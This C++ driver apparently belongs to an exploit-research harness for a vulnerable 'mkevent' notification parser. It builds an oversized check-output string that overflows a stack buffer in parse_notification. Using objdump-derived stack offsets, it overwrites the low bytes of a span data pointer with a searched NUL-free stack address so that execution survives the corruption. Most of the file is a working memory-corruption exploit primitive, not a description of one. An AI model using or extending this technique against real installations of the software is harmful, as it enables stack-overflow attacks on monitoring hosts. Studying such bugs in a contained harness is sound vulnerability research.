// Bounded W369 experiment: where does a NUL-free check-output copy break the
// real parser? Includes the pinned vulnerable source verbatim; only main is
// renamed. This driver passes ordinary NUL-terminated argv-style C strings to
// parse_notification, exactly as the real -n path does.
#define main mkevent_program_main
#include MKEVENT_SOURCE
#undef main

#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <iostream>
#include <span>
#include <string>
#include <vector>

namespace {
// Read-only objdump of harness/bin/vuln-plain (no-PIE, -O0) places the span
// object at rbp-0x58 and message[] at rbp-0x20e0, so the span data pointer is
// message+8328. With the fixed 44-byte header below, that is text offset 8284.
constexpr std::size_t kSpanTextOffset = 8328 - 44;

void write_low_bytes(std::vector<char> &text, std::size_t offset,
                     std::uintptr_t value, unsigned count) {
    for (unsigned i = 0; i < count; ++i) {
        const auto byte = static_cast<unsigned char>(value >> (8 * i));
        if (byte == 0) {
            std::cerr << "NUL in chosen low bytes; use another length\n";
            std::exit(65);
        }
        text.at(offset + i) = static_cast<char>(byte);
    }
}
}  // namespace

int main(int argc, char **argv) {
    if (argc < 3) {
        std::cerr << "usage: span_driver preserve LENGTH | fill LENGTH [BYTE]\n";
        return 64;
    }
    const std::size_t length = std::strtoull(argv[2], nullptr, 10);
    const bool preserve = std::strcmp(argv[1], "preserve") == 0;
    if (!preserve && std::strcmp(argv[1], "fill") != 0) {
        std::cerr << "unknown mode\n";
        return 64;
    }
    if (preserve && length < kSpanTextOffset + 6) {
        std::cerr << "length too short to reach the span pointer\n";
        return 64;
    }
    const int byte = argc > 3 && !preserve
                         ? static_cast<int>(std::strtol(argv[3], nullptr, 0))
                         : 0x41;
    std::vector<char> text(length, static_cast<char>(byte));

    char facility[] = "1";
    char remote[] = "127.0.0.1";
    char state[] = "2";
    char hostname[] = "myhost";
    char service[] = "myservice";
    char sl[] = "10";
    char contact[] = "admin";
    char *args[8]{};

    if (preserve) {
        // Rebuild a canonical span data pointer using only nonzero text bytes
        // for its low six bytes. Byte 6 comes from parse_notification's own
        // trailing NUL; byte 7 is never reached by this length. Search a
        // nearby stack window for an address whose [1] slot holds a readable
        // C string, so the repair needs no debugger write.
        const auto base = reinterpret_cast<std::uintptr_t>(&args[0]);
        std::uintptr_t chosen = 0;
        for (int off = 0; off <= 512 && chosen == 0; ++off) {
            const auto candidate = base + static_cast<std::uintptr_t>(off);
            bool has_nul = false;
            for (unsigned i = 0; i < 6; ++i) {
                if (((candidate >> (8 * i)) & 0xff) == 0) has_nul = true;
            }
            if (has_nul) continue;
            const auto *value = *reinterpret_cast<char *const *>(candidate + 8);
            const auto address = reinterpret_cast<std::uintptr_t>(value);
            if (address < base - 0x1000 || address > base + 0x1000) continue;
            if (std::strlen(value) > 512) continue;
            chosen = candidate;
        }
        if (chosen == 0) {
            std::cerr << "no NUL-free span candidate in stack window\n";
            return 66;
        }
        std::fprintf(stderr, "SPAN_DATA=%p CHOSEN=%p\n",
                     reinterpret_cast<void *>(base),
                     reinterpret_cast<void *>(chosen));
        write_low_bytes(text, kSpanTextOffset, chosen, 6);
    }
    text.push_back('\0');

    args[0] = facility;
    args[1] = remote;
    args[2] = state;
    args[3] = hostname;
    args[4] = service;
    args[5] = text.data();
    args[6] = sl;
    args[7] = contact;
    auto notification = parse_notification(std::span<char *const>(args));
    std::cout << "MESSAGE_SIZE=" << notification->message.size() << "\n";
    return 0;
}
